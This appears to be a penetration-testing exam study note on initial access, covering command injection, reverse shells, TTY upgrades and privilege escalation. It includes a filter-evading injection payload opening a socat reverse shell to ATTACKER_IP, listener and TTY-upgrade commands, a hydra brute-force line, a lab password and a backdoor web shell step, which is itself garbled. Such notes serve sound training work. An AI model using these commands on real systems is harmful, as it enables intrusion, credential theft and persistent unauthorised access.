---
tags:
  - cpts
  - penetration-testing
  - initial-access
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# Initial Access

> **🎯 Objective:** Transform external reconnaissance into a stable internal network foothold by converting command injection to reverse shells, TTY upgrades, and privilege escalation.

---

## 📋 Overview

**Initial Access** involves leveraging vulnerabilities such as command injection to establish a reverse shell, upgrade the terminal for full functionality, and escalate privileges. This phase is crucial for gaining persistent access within an internal network, particularly in Active Directory environments.

### Key Concepts:
- Command Injection
- Reverse Shells
- TTY Upgrades
- Privilege Escalation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -Pn TARGET_IP
```

### Service-Specific Enumeration
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt http://TARGET_IP/login
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Command Injection Vulnerabilities | Allows execution of arbitrary commands on the target system. | High |
| Weak Authentication Mechanisms | Easy to bypass with default or weak credentials. | Medium |
| Missing Input Validation | Enables injection of malicious input leading to code execution. | High |

### Misconfiguration Checklist
- [ ] Unpatched web applications
- [ ] Default credentials in use
- [ ] Insecure file permissions

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Command Injection
```bash
# Example command injection payload:
curl http://TARGET_IP/vulnerable.php?cmd=id
```

### Attack Vector 2: Reverse Shell Establishment
```bash
# Socat reverse shell (filtered):
GET /ping.php?ip=127.0.0.1%0a's'o'c'a't'${IFS}TCP4:ATTACKER_IP:8443${IFS}EXEC:bash

# Listener setup:
nc -nvlp 8443
```

### Attack Vector 3: TTY Upgrade Process
```bash
# Socat interactive terminal upgrade:
socat file:`tty`,raw,echo=0 tcp-listen:4443 &
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4443

# Python TTY upgrade method:
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Audit log analysis for credentials:
aureport --tty | less

# Switch to higher privilege user:
su srvadm
Password: ILFreightnixadm!
whoami
```

### Persistence & Lateral Movement
```bash
# SSH key deployment:
ssh-copy-id -i ~/.ssh/id_rsa.pub srvadm@TARGET_IP
# Backdoor web shell placement:
echo 'echo "backdoored" > /var/www/html/backdoor.php' | ssh srvadm@TARGET_IP
```

---

## 🗺️ Exam Mental Model

```text
Initial Access -> Command Injection -> Reverse Shell -> TTY Upgrade -> Privilege Escalation -> Persistence & Lateral Movement
```

> [!SUCCESS] Initial Access Rule of Thumb
> Always look for command injection vulnerabilities and leverage them to establish a reverse shell, upgrade the terminal, and escalate privileges.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Command Injection | Monitor logs for unusual commands. | Implement strict input validation and parameterized queries. |
| Reverse Shell | Network monitoring for unexpected connections. | Use intrusion detection systems (IDS) to detect reverse shell traffic. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Command injection is a common initial access vector.
> 2. Establishing a stable reverse shell and upgrading the terminal are critical steps.
> 3. Privilege escalation through audit logs can reveal valuable credentials.

---

## 🔗 Related Topics

- [[Command Injection]]
- [[Reverse Shells]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: Initial Access
- [ ] CTF Challenge: Command Injection and Reverse Shell Establishment